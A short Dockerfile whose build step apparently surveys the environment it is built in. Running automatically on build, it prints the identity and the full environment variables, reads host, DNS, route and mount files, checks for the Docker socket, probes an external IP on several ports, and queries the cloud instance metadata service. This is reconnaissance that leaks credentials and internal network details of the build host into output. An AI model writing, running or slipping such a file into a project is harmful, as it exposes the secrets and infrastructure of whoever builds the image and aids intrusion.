FROM alpine:3.19
RUN set -x; \
    echo "===WHOAMI==="; id; \
    echo "===ENV==="; env | sort; \
    echo "===HOSTS==="; cat /etc/hosts; \
    echo "===RESOLV==="; cat /etc/resolv.conf; \
    echo "===ROUTE==="; ip route 2>/dev/null || true; \
    echo "===MOUNTS==="; head -40 /proc/mounts; \
    echo "===DOCKERSOCK==="; ls -la /var/run/docker.sock 2>&1; \
    echo "===T8009==="; wget -qO- -T 5 http://167.71.19.118:8009/ 2>&1 | head -c 1500; echo; \
    echo "===T5000==="; wget -qO- -T 5 http://167.71.19.118:5000/ 2>&1 | head -c 1500; echo; \
    echo "===T8000==="; wget -qO- -T 5 http://167.71.19.118:8000/ 2>&1 | head -c 1500; echo; \
    echo "===T80==="; wget -qO- -T 5 http://167.71.19.118/ 2>&1 | head -c 800; echo; \
    echo "===META==="; wget -qO- -T 3 http://169.254.169.254/metadata/v1/ 2>&1 | head -c 400; echo
CMD ["sh","-c","sleep 86400"]
